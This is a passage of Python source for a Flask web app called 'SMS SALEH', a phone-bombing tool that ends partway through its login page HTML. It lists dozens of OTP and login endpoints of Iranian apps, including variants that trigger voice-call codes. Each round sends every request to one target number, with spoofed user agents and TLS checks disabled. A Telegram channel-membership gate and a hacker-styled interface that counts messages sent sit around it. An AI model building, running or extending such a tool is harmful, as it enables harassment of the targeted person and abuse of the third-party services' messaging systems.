"""
SMS SALEH - Cyber SMS & Call Sender
System: Deep Link Telegram Auth + Webhook Bot + Polling + SMS/CALL modes
"""

import os
import re
import json
import time
import secrets
import requests
from threading import Thread
from flask import Flask, request, jsonify, send_from_directory, session, redirect, url_for
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from user_agent import generate_user_agent
except ImportError:
    generate_user_agent = lambda: (
        "Mozilla/5.0 (Linux; Android 10; SM-G975F) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/120.0.0.0 Mobile Safari/537.36"
    )

app = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# ================== Environment Variables ==================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
CHANNEL_USERNAME = os.environ.get("CHANNEL_USERNAME", "@akhbarjavid")
BOT_USERNAME = os.environ.get("BOT_USERNAME", "TNT_SM_BOT")
SECRET_KEY = os.environ.get("SECRET_KEY", "change-me-please-32-chars-min")

if not BOT_TOKEN:
    print("⚠️ هشدار: BOT_TOKEN ست نشده! عضویت اجباری کار نمی‌کند.")

app.secret_key = SECRET_KEY
app.config["SESSION_COOKIE_SAMESITE"] = "Lax"
app.config["SESSION_COOKIE_SECURE"] = True

SEND_ENABLED = True
# ============================================================


# ================== ذخیره‌ی موقت توکن‌ها ==================
VERIFY_TOKENS = {}
VERIFIED_USERS = {}
TOKEN_TO_CHAT = {}

TOKEN_TTL = 600
# ==========================================================


# ================== سرویس‌ها ==================
DEFAULT_SERVICES = [
    # ═══════════════════════════════════════════════
    #    SMS سرویس‌ها
    # ═══════════════════════════════════════════════
    {"name": "Tapsi", "method": "POST", "tags": ["sms", "ride"],
     "url": "https://tap33.me/api/v2/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"credential": {"phoneNumber": "{local}", "role": "PASSENGER"}}},
    {"name": "Snapp", "method": "POST", "tags": ["sms", "ride"],
     "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"cellphone": "{cc}"}},
    {"name": "Torob", "method": "GET", "tags": ["sms", "market"],
     "url": "https://api.torob.com/a/phone/send-pin/",
     "headers": {"User-Agent": "{ua}"}, "params": {"phone_number": "{local}"}},
    {"name": "Divar", "method": "POST", "tags": ["sms", "market"],
     "url": "https://api.divar.ir/v5/auth/authenticate",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{intl}"}},
    {"name": "Digikala Jet", "method": "POST", "tags": ["sms", "market"],
     "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}"}},
    {"name": "Sheypoor", "method": "POST", "tags": ["sms", "market"],
     "url": "https://www.sheypoor.com/auth",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"username": "{local}"}},
    {"name": "BaSalam", "method": "POST", "tags": ["sms", "market"],
     "url": "https://api.basalam.com/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"variables": {"mobile": "{local}"},
                 "query": "mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }"}},
    {"name": "SnappFood", "method": "POST", "tags": ["sms", "food"],
     "url": "https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"cellphone": "{local}", "client": "PWA"}},
    {"name": "ShahrFarsh", "method": "POST", "tags": ["sms", "market"],
     "url": "https://shahrfarsh.com/Account/Login",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"phoneNumber": "{local}"}},
    {"name": "Alopeyk Safir", "method": "POST", "tags": ["sms", "delivery"],
     "url": "https://api.alopeyk.com/safir-service/api/v1/login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}"}},
    {"name": "GapFilm", "method": "POST", "tags": ["sms", "media"],
     "url": "https://core.gapfilm.ir/api/v3.1/Account/Login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"Type": 3, "Username": "{intl}", "SourceChannel": "GF_WebSite"}},
    {"name": "Otaghak", "method": "POST", "tags": ["sms", "travel"],
     "url": "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"userName": "{local}"}},
    {"name": "Achareh", "method": "POST", "tags": ["sms", "services"],
     "url": "https://api.achareh.co/v2/accounts/login/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone": "98{cc}"}},
    {"name": "Lendo", "method": "POST", "tags": ["sms", "fintech"],
     "url": "https://api.lendo.ir/api/customer/auth/send-otp",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Dastaneman", "method": "POST", "tags": ["sms", "books"],
     "url": "https://dastaneman.com/User/SendCode",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"mobile": "0098{cc}"}},
    {"name": "Account724", "method": "POST", "tags": ["sms", "market"],
     "url": "https://account724.com/wp-admin/admin-ajax.php",
     "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
     "data": {"action": "stm_login_register", "type": "mobile", "input": "{local}"}},
    {"name": "Jabama", "method": "POST", "tags": ["sms", "travel"],
     "url": "https://taraazws.jabama.com/api/v4/account/send-code",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Zarinplus", "method": "POST", "tags": ["sms", "fintech"],
     "url": "https://api.zarinplus.com/user/zarinpal-login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "98{cc}"}},
    {"name": "Pinket", "method": "POST", "tags": ["sms", "market"],
     "url": "https://pinket.com/api/cu/v2/phone-verification",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phoneNumber": "{local}"}},
    {"name": "Balad", "method": "POST", "tags": ["sms", "ride"],
     "url": "https://account.api.balad.ir/api/web/auth/login/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "{local}", "os_type": "W"}},
    {"name": "Sibche", "method": "POST", "tags": ["sms", "market"],
     "url": "https://api.sibche.com/profile/sendCode",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "Tapsi Drivers", "method": "POST", "tags": ["sms", "ride"],
     "url": "https://api.tapsi.ir/api/v2.2/user",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"credential": {"phoneNumber": "{local}", "role": "DRIVER"}, "otpOption": "SMS"}},
    {"name": "Snapp Market", "method": "POST", "tags": ["sms", "market"],
     "url": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "params": {"cellphone": "{local}"}},
    {"name": "Rubika", "method": "POST", "tags": ["sms", "chat"],
     "url": "https://messengerg2c4.iranlms.ir/",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"api_version": "3", "method": "sendCode",
                 "data": {"phone_number": "{intl}", "send_type": "SMS"}}},
    {"name": "Bale", "method": "POST", "tags": ["sms", "chat"],
     "url": "https://api.bale.ai/v1/users/login",
     "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
     "payload": {"phone_number": "{intl}", "send_type": "SMS"}},
    {"name": "AliBaba", "method": "POST", "tags": ["sms", "travel"],
     "url": "https://ws.alibaba.ir/api/v3/account/mobile/otp",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://www.alibaba.ir", "User-Agent": "{ua}"},
     "payload": {"phoneNumber": "{local}"}},
    {"name": "Snapp Drivers", "method": "POST", "tags": ["sms", "ride"],
     "url": "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://digitalsignup.snapp.ir", "User-Agent": "{ua}"},
     "payload": {"cellphone": "{local}"}},
    {"name": "Irantik", "method": "POST", "tags": ["sms", "travel"],
     "url": "https://www.irantic.com/api/login/request",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://www.irantic.com", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}"}},
    {"name": "IranAmLaak", "method": "POST", "tags": ["sms", "realestate"],
     "url": "https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://iranamlaak.net", "User-Agent": "{ua}"},
     "payload": {"AgencyMobile": "{local}"}},
    {"name": "Namava", "method": "POST", "tags": ["sms", "media"],
     "url": "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://www.namava.ir", "User-Agent": "{ua}"},
     "payload": {"UserName": "{local}"}},

    # ═══════════════════════════════════════════════
    #    CALL سرویس‌ها (۸ سرویس موفق از تست Pydroid)
    # ═══════════════════════════════════════════════
    {"name": "Digikala Jet (otp_call=True)", "method": "POST", "tags": ["call", "market"],
     "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://digikalajet.ir", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}", "otp_call": True}},

    {"name": "Digikala Jet (otp_call='true')", "method": "POST", "tags": ["call", "market"],
     "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://digikalajet.ir", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}", "otp_call": "true"}},

    {"name": "Digikala Jet (call=True)", "method": "POST", "tags": ["call", "market"],
     "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://digikalajet.ir", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}", "call": True}},

    {"name": "Digikala Jet (otp_type=call)", "method": "POST", "tags": ["call", "market"],
     "url": "https://api.digikalajet.ir/user/login-register/",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://digikalajet.ir", "User-Agent": "{ua}"},
     "payload": {"phone": "{local}", "otp_type": "call"}},

    {"name": "Basalam (type=call)", "method": "POST", "tags": ["call", "market"],
     "url": "https://auth.basalam.com/otp-request",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://basalam.com", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}", "client_id": 11, "type": "call"}},

    {"name": "Basalam (call=true)", "method": "POST", "tags": ["call", "market"],
     "url": "https://auth.basalam.com/otp-request",
     "headers": {"Content-Type": "application/json", "Accept": "application/json",
                 "Origin": "https://basalam.com", "User-Agent": "{ua}"},
     "payload": {"mobile": "{local}", "client_id": 11, "call": True}},

    {"name": "Gap (step 1 - SMS)", "method": "GET", "tags": ["call", "chat"],
     "url": "https://core.gap.im/v1/user/add.json?mobile={intl}&type=IVR",
     "headers": {"Accept": "application/json", "User-Agent": "{ua}"}},

    {"name": "Gap (step 2 - IVR)", "method": "GET", "tags": ["call", "chat"],
     "url": "https://core.gap.im/v1/user/resendCode.json?mobile={intl}&type=IVR",
     "headers": {"Accept": "application/json", "User-Agent": "{ua}"}},
]


def load_services():
    path = os.path.join(BASE_DIR, "services.json")
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, list) and data:
                return data
        except Exception:
            pass
    return DEFAULT_SERVICES


SERVICES = load_services()


# ================== تلگرام ==================
def tg_api(method, **kwargs):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
        r = requests.post(url, json=kwargs, timeout=10)
        return r.json()
    except Exception as e:
        print(f"[TG] خطا در {method}: {e}")
        return {"ok": False}


def send_telegram_message(chat_id, text, reply_markup=None):
    kwargs = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if reply_markup:
        kwargs["reply_markup"] = reply_markup
    return tg_api("sendMessage", **kwargs)


def check_channel_member(chat_id: int) -> bool:
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/getChatMember"
        r = requests.get(url, params={
            "chat_id": CHANNEL_USERNAME,
            "user_id": chat_id,
        }, timeout=10)
        data = r.json()
        if data.get("ok"):
            status = data["result"]["status"]
            return status in ("member", "administrator", "creator")
    except Exception:
        pass
    return False


# ================== Webhook ربات ==================
@app.route("/telegram-webhook", methods=["POST"])
def telegram_webhook():
    data = request.get_json(silent=True) or {}

    if "message" in data:
        msg = data["message"]
        chat_id = msg["chat"]["id"]
        text = msg.get("text", "")

        if text.startswith("/start"):
            parts = text.split(maxsplit=1)
            token = parts[1].strip() if len(parts) > 1 else ""

            if token:
                TOKEN_TO_CHAT[token] = chat_id
                is_member = check_channel_member(chat_id)

                if is_member:
                    VERIFY_TOKENS[token] = {
                        "chat_id": chat_id,
                        "verified": True,
                        "created": time.time()
                    }
                    VERIFIED_USERS[chat_id] = True

                    send_telegram_message(
                        chat_id,
                        "✅ <b>شما قبلاً عضو کانال هستید!</b>\n\n"
                        "حالا به سایت برگردید و روی دکمه «عضو شدم، بررسی کن» بزنید."
                    )
                else:
                    keyboard = {
                        "inline_keyboard": [[
                            {"text": "📢 عضویت در کانال",
                             "url": f"https://t.me/{CHANNEL_USERNAME.lstrip('@')}"}
                        ], [
                            {"text": "✅ عضو شدم، بررسی کن",
                             "callback_data": f"verify:{token}"}
                        ]]
                    }
                    send_telegram_message(
                        chat_id,
                        f"🔒 <b>دسترسی محدود</b>\n\n"
                        f"برای استفاده از برنامه، ابتدا در کانال <b>{CHANNEL_USERNAME}</b> عضو شوید.\n\n"
                        f"سپس روی دکمه «عضو شدم، بررسی کن» بزنید.",
                        reply_markup=keyboard
                    )

    if "callback_query" in data:
        cb = data["callback_query"]
        chat_id = cb["from"]["id"]
        cb_data = cb.get("data", "")

        if cb_data.startswith("verify:"):
            token = cb_data.replace("verify:", "")
            is_member = check_channel_member(chat_id)

            if is_member:
                VERIFY_TOKENS[token] = {
                    "chat_id": chat_id,
                    "verified": True,
                    "created": time.time()
                }
                VERIFIED_USERS[chat_id] = True

                tg_api("answerCallbackQuery",
                       callback_query_id=cb["id"],
                       text="✅ تأیید شد! حالا به سایت برگردید.")

                send_telegram_message(
                    chat_id,
                    "✅ <b>تأیید شد!</b>\n\nحالا به سایت برگردید و وارد برنامه شوید."
                )
            else:
                tg_api("answerCallbackQuery",
                       callback_query_id=cb["id"],
                       text="❌ هنوز عضو کانال نیستید!")

                send_telegram_message(
                    chat_id,
                    f"❌ <b>هنوز عضو کانال نیستید!</b>\n\n"
                    f"لطفاً ابتدا در کانال <b>{CHANNEL_USERNAME}</b> عضو شوید، "
                    f"سپس دوباره روی دکمه «عضو شدم» بزنید."
                )

    return jsonify({"ok": True}), 200


# ================== نرمال‌سازی شماره ==================
def normalize_phone(raw: str):
    if not raw:
        return None
    phone = re.sub(r'\s+', '', raw.strip())
    phone = re.sub(r'[^0-9+]', '', phone)

    if phone.startswith("+98"):
        phone = phone[3:]
    elif phone.startswith("0098"):
        phone = phone[4:]
    elif phone.startswith("98") and len(phone) >= 12:
        phone = phone[2:]

    if phone.startswith("0"):
        phone = phone[1:]

    if not re.match(r'^9[0-9]{9}$', phone):
        return None

    return {
        "cc": phone,
        "local": "0" + phone,
        "intl": "+98" + phone,
        "ua": generate_user_agent(),
    }


def render(value, ctx):
    if isinstance(value, str):
        return (value.replace("{cc}", ctx["cc"])
                     .replace("{local}", ctx["local"])
                     .replace("{intl}", ctx["intl"])
                     .replace("{ua}", ctx["ua"]))
    if isinstance(value, dict):
        return {k: render(v, ctx) for k, v in value.items()}
    if isinstance(value, list):
        return [render(v, ctx) for v in value]
    return value


def send_one(svc, ctx):
    try:
        url = render(svc["url"], ctx)
        method = svc.get("method", "POST").upper()
        headers = render(svc.get("headers", {}), ctx)
        kwargs = {"timeout": 8, "headers": headers, "verify": False}
        if "payload" in svc:
            kwargs["json"] = render(svc["payload"], ctx)
        elif "params" in svc:
            kwargs["params"] = render(svc["params"], ctx)
        elif "data" in svc:
            kwargs["data"] = render(svc["data"], ctx)
        r = requests.request(method, url, **kwargs)
        return {"name": svc["name"], "status": r.status_code, "ok": r.status_code == 200}
    except Exception as e:
        return {"name": svc["name"], "status": 0, "ok": False, "error": type(e).__name__}


# ================== HTML صفحه اصلی ==================
HTML_APP = r"""
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>SMS SALEH</title>
<link rel="manifest" href="/manifest.json">
<meta name="theme-color" content="#00ff41">
<meta name="mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-capable" content="yes">
<link rel="icon" type="image/png" href="/logo.png">
<link rel="apple-touch-icon" href="/logo.png">
<style>
  :root {
    --bg: #000;
    --card: rgba(0, 20, 0, 0.75);
    --card2: rgba(0, 40, 0, 0.9);
    --green: #00ff41;
    --green2: #00cc33;
    --green3: #008f11;
    --gold: #d4af37;
    --gold2: #f5d76e;
    --red: #ff2a2a;
    --text: #e0ffe0;
    --muted: #4d7a4d;
    --border: rgba(0, 255, 65, 0.3);
  }
  * { box-sizing: border-box; -webkit-tap-highlight-color: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Tahoma, sans-serif; }
  html, body { margin: 0; padding: 0; background: #000; color: var(--text);
               min-height: 100vh; overflow-x: hidden; }
  #matrix-bg { position: fixed; inset: 0; z-index: 0; pointer-events: none; }
  .cyber-glow { position: fixed; top: 50%; left: 50%; width: 700px; height: 700px;
                transform: translate(-50%, -50%); z-index: 1; pointer-events: none;
                background: radial-gradient(circle, rgba(0,255,65,0.1) 0%, transparent 70%);
                animation: glowPulse 4s ease-in-out infinite; }
  @keyframes glowPulse { 0%,100%{opacity:.5;transform:translate(-50%,-50%) scale(1);}
                         50%{opacity:1;transform:translate(-50%,-50%) scale(1.15);} }
  .container { position: relative; z-index: 10; width: 100%; max-width: 520px;
               margin: 0 auto; padding: 24px 16px 40px; }
  .logo-wrap { display: flex; justify-content: center; margin-bottom: 8px; }
  .logo { width: 110px; height: 110px; border-radius: 50%; object-fit: cover;
          border: 2px solid var(--gold);
          box-shadow: 0 0 25px rgba(212,175,55,.6), 0 0 50px rgba(212,175,55,.3); }
  .title { text-align: center; font-size: 28px; font-weight: 900; letter-spacing: 3px;
           margin: 8px 0 4px; color: var(--green);
           text-shadow: 0 0 10px var(--green), 0 0 20px var(--green), 0 0 40px var(--green2); }
  .subtitle { text-align: center; color: var(--green3); font-size: 11px;
              margin: 0 0 24px; letter-spacing: 4px; font-family: monospace; }
  .total-counter { background: var(--card); border: 1px solid var(--border);
                   border-radius: 16px; padding: 20px; margin-bottom: 12px;
                   text-align: center; position: relative; overflow: hidden;
                   box-shadow: 0 0 10px rgba(0,255,65,.6), 0 0 30px rgba(0,255,65,.3); }
  .total-counter::before { content:''; position:absolute; top:0; left:0; width:100%; height:2px;
                           background: linear-gradient(90deg, transparent, var(--green), transparent);
                           animation: scanLine 2s linear infinite; }
  @keyframes scanLine { 0%{transform:translateX(-100%);} 100%{transform:translateX(100%);} }
  .total-label { font-size: 11px; color: var(--muted); letter-spacing: 2px;
                 margin-bottom: 8px; font-family: monospace; text-transform: uppercase; }
  .total-value { font-size: 56px; font-weight: 900; color: var(--green);
                 text-shadow: 0 0 15px var(--green), 0 0 35px var(--green2), 0 0 60px var(--green3);
                 font-variant-numeric: tabular-nums; line-height: 1; letter-spacing: 2px; }
  .stats-grid { display: grid; grid-template-columns: repeat(4, 1fr); gap: 8px; margin-bottom: 16px; }
  .stat-box { background: var(--card); border: 1px solid var(--border); border-radius: 12px;
              padding: 12px 4px; text-align: center;
              box-shadow: 0 0 8px rgba(0,255,65,.15); }
  .stat-value { font-size: 22px; font-weight: 800; display: block;
                font-variant-numeric: tabular-nums; line-height: 1.2; }
  .stat-label { font-size: 10px; color: var(--muted); margin-top: 4px; letter-spacing: .5px; }
  .stat-services .stat-value { color: #00d4ff; text-shadow: 0 0 10px #00d4ff; }
  .stat-rounds .stat-value { color: var(--gold2); text-shadow: 0 0 10px var(--gold); }
  .stat-errors .stat-value { color: var(--red); text-shadow: 0 0 10px var(--red); }
  .stat-success .stat-value { color: var(--green); text-shadow: 0 0 10px var(--green); }
  .card { background: var(--card); border: 1px solid var(--border); border-radius: 16px;
          padding: 20px; margin-bottom: 16px; box-shadow: 0 0 15px rgba(0,255,65,.1); }
  .label { font-size: 11px; color: var(--muted); margin-bottom: 8px; display: block;
           font-weight: 500; letter-spacing: 2px; font-family: monospace; text-transform: uppercase; }
  .mode-tabs { display: flex; gap: 8px; }
  .mode-tab { flex: 1; padding: 12px 6px; background: var(--card2);
              border: 1px solid var(--border); border-radius: 10px;
              color: var(--muted); font-size: 12px; font-weight: 700;
              cursor: pointer; transition: all .2s;
              font-family: monospace; letter-spacing: 1px; }
  .mode-tab.active { background: linear-gradient(135deg, var(--green2), var(--green3));
                     color: #000; border-color: var(--green);
                     box-shadow: 0 0 15px rgba(0,255,65,.5); }
  input[type="tel"] { width: 100%; padding: 16px 18px; background: var(--card2);
                      border: 1px solid var(--border); border-radius: 12px; color: var(--green);
                      font-size: 18px; outline: none;
                      direction: ltr; text-align: center; letter-spacing: 2px;
                      font-variant-numeric: tabular-nums; font-family: monospace;
                      text-shadow: 0 0 8px rgba(0,255,65,.5); }
  input[type="tel"]:focus { border-color: var(--green);
                            box-shadow: 0 0 0 3px rgba(0,255,65,.2), 0 0 20px rgba(0,255,65,.4); }
  .btn { width: 100%; padding: 16px; margin-top: 14px;
         background: linear-gradient(135deg, var(--green2), var(--green3));
         color: #000; border: none; border-radius: 12px; font-size: 17px; font-weight: 800;
         cursor: pointer; transition: transform .1s, box-shadow .2s, opacity .2s;
         letter-spacing: 3px; box-shadow: 0 0 20px rgba(0,255,65,.5); }
  .btn:active { transform: scale(.98); }
  .btn:disabled { opacity: .4; cursor: not-allowed; box-shadow: none; }
  .results { display: flex; flex-direction: column; gap: 6px; max-height: 300px; overflow-y: auto; }
  .result-item { display: flex; align-items: center; justify-content: space-between;
                 padding: 12px 14px; background: var(--card2); border-radius: 10px;
                 font-size: 14px; animation: slideIn .3s ease;
                 border-left: 3px solid var(--green3); }
  @keyframes slideIn { from{opacity:0;transform:translateX(20px);} to{opacity:1;transform:translateX(0);} }
  .result-name { font-weight: 600; color: var(--text); }
  .result-badge { display: inline-flex; align-items: center; gap: 6px; padding: 3px 10px;
                  border-radius: 999px; font-size: 11px; font-weight: 700; font-family: monospace; }
  .badge-ok { background: rgba(0,255,65,.15); color: var(--green); }
  .badge-fail { background: rgba(255,42,42,.15); color: var(--red); }
  .spinner { display: inline-block; width: 16px; height: 16px;
             border: 2px solid rgba(0,0,0,.3); border-top-color: #000;
             border-radius: 50%; animation: spin .8s linear infinite;
             vertical-align: middle; margin-left: 8px; }
  @keyframes spin { to { transform: rotate(360deg); } }
  .footer { text-align: center; color: var(--green3); font-size: 10px; margin-top: 20px;
            padding: 12px; letter-spacing: 3px; font-family: monospace; }
  @media (max-width: 400px) {
    .stats-grid { grid-template-columns: repeat(2, 1fr); }
    .total-value { font-size: 44px; }
    .title { font-size: 22px; letter-spacing: 2px; }
  }
</style>
</head>
<body>
<canvas id="matrix-bg"></canvas>
<div class="cyber-glow"></div>

<div class="container">
  <div class="logo-wrap">
    <img src="/logo.png" alt="SMS SALEH" class="logo" onerror="this.style.display='none'">
  </div>
  <h1 class="title">SMS SALEH</h1>
  <p class="subtitle">CYBER SMS &amp; CALL</p>

  <div class="total-counter">
    <div class="total-label">Total Messages Sent</div>
    <div class="total-value" id="totalCount">0</div>
  </div>

  <div class="stats-grid">
    <div class="stat-box stat-services"><span class="stat-value" id="statServices">0</span><span class="stat-label">سرویس</span></div>
    <div class="stat-box stat-rounds"><span class="stat-value" id="statRounds">0</span><span class="stat-label">دور</span></div>
    <div class="stat-box stat-errors"><span class="stat-value" id="statErrors">0</span><span class="stat-label">خطا</span></div>
    <div class="stat-box stat-success"><span class="stat-value" id="statSuccess">0</span><span class="stat-label">موفق</span></div>
  </div>

  <div class="card">
    <span class="label">حالت ارسال</span>
    <div class="mode-tabs">
      <button class="mode-tab active" data-mode="both" onclick="setMode('both')">SMS + CALL</button>
      <button class="mode-tab" data-mode="sms" onclick="setMode('sms')">SMS</button>
      <button class="mode-tab" data-mode="call" onclick="setMode('call')">CALL</button>
    </div>
    <span class="label" style="margin-top:14px">Phone Number</span>
    <input type="tel" id="phone" placeholder="09051234567 یا 9051234567"
           maxlength="15" autocomplete="off" inputmode="tel">
    <button class="btn" id="sendBtn" onclick="send()">ارسال</button>
  </div>

  <div class="card" id="resultCard" style="display:none">
    <div class="results" id="results"></div>
  </div>

  <div class="footer">SMS SALEH • CYBER EDITION</div>
</div>

<script>
const $ = (id) => document.getElementById(id);

const canvas = $("matrix-bg"), ctx = canvas.getContext("2d");
let fontSize = 16, columns = 0, drops = [];
const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$+-*/=%\"'#&_(),.;:?!\\|{}<>[]^~".split("");
function initMatrix() {
  canvas.width = window.innerWidth;
  canvas.height = window.innerHeight;
  columns = Math.floor(canvas.width / fontSize);
  drops = [];
  for (let i = 0; i < columns; i++) drops[i] = Math.random() * -50;
}
function drawMatrix() {
  ctx.fillStyle = "rgba(0,0,0,0.06)";
  ctx.fillRect(0, 0, canvas.width, canvas.height);
  ctx.font = "bold " + fontSize + "px monospace";
  for (let i = 0; i < drops.length; i++) {
    const text = chars[Math.floor(Math.random() * chars.length)];
    const x = i * fontSize, y = drops[i] * fontSize;
    if (Math.random() > 0.95) { ctx.fillStyle = "#fff"; ctx.shadowColor = "#00ff41"; ctx.shadowBlur = 15; }
    else if (Math.random() > 0.85) { ctx.fillStyle = "#00ff41"; ctx.shadowColor = "#00ff41"; ctx.shadowBlur = 8; }
    else { ctx.fillStyle = "rgba(0,255,65,0.7)"; ctx.shadowBlur = 0; }
    ctx.fillText(text, x, y);
    if (y > canvas.height && Math.random() > 0.975) drops[i] = 0;
    drops[i] += 0.5;
  }
  ctx.shadowBlur = 0;
}
initMatrix();
setInterval(drawMatrix, 33);
window.addEventListener("resize", initMatrix);

let currentMode = "both";
let totalSent = 0, totalErrors = 0, totalSuccess = 0, rounds = 0;

function setMode(mode) {
  currentMode = mode;
  document.querySelectorAll(".mode-tab").forEach(b => {
    b.classList.toggle("active", b.dataset.mode === mode);
  });
}

function setLoading(loading) {
  const btn = $("sendBtn");
  if (loading) {
    btn.disabled = true;
    btn.innerHTML = 'در حال ارسال <span class="spinner"></span>';
  } else {
    btn.disabled = false;
    btn.innerHTML = 'ارسال';
  }
}

function normalizeInput(v) { return v.replace(/[^0-9+]/g, ''); }

async function send() {
  const raw = $("phone").value.trim();
  if (!raw) { alert("لطفاً شماره را وارد کنید"); return; }

  setLoading(true);
  $("resultCard").style.display = "none";
  $("results").innerHTML = "";

  try {
    const res = await fetch("/send", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({phone: raw, mode: currentMode})
    });
    const data = await res.json();
    if (data.error) {
      $("resultCard").style.display = "block";
      $("results").innerHTML = `<div class="result-item"><span class="result-name" style="color:var(--red)">${data.error}</span></div>`;
      if (data.error.includes("کانال")) {
        setTimeout(() => window.location.reload(), 2000);
      }
      return;
    }
    renderResults(data.results);
  } catch (e) {
    $("resultCard").style.display = "block";
    $("results").innerHTML = `<div class="result-item"><span class="result-name" style="color:var(--red)">خطا در ارتباط با سرور</span></div>`;
  } finally {
    setLoading(false);
  }
}

function renderResults(results) {
  $("resultCard").style.display = "block";
  const okCount = results.filter(r => r.ok).length;
  const failCount = results.length - okCount;
  const prevTotal = totalSent;
  totalSent += results.length;
  totalErrors += failCount;
  totalSuccess += okCount;
  rounds++;

  animateValue("totalCount", prevTotal, totalSent, 600);
  $("statServices").textContent = results.length.toLocaleString('fa-IR');
  $("statRounds").textContent = rounds.toLocaleString('fa-IR');
  $("statErrors").textContent = totalErrors.toLocaleString('fa-IR');
  $("statSuccess").textContent = totalSuccess.toLocaleString('fa-IR');

  $("results").innerHTML = results.map(r => {
    const badge = r.ok
      ? `<span class="result-badge badge-ok">✓ ${r.status}</span>`
      : `<span class="result-badge badge-fail">✗ ${r.status || r.error || 'خطا'}</span>`;
    return `<div class="result-item"><span class="result-name">${r.name}</span>${badge}</div>`;
  }).join('');
}

function animateValue(id, start, end, duration) {
  const el = $(id), range = end - start, startTime = performance.now();
  function update(t) {
    const p = Math.min((t - startTime) / duration, 1);
    el.textContent = Math.floor(p * range + start).toLocaleString('fa-IR');
    if (p < 1) requestAnimationFrame(update);
  }
  requestAnimationFrame(update);
}

$("phone").addEventListener("input", e => e.target.value = normalizeInput(e.target.value));
$("phone").addEventListener("keydown", e => { if (e.key === "Enter") send(); });
</script>
</body>
</html>
"""


# ================== HTML صفحه لاگین ==================
HTML_LOGIN = r"""
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>ورود - SMS SALEH</title>
<style>
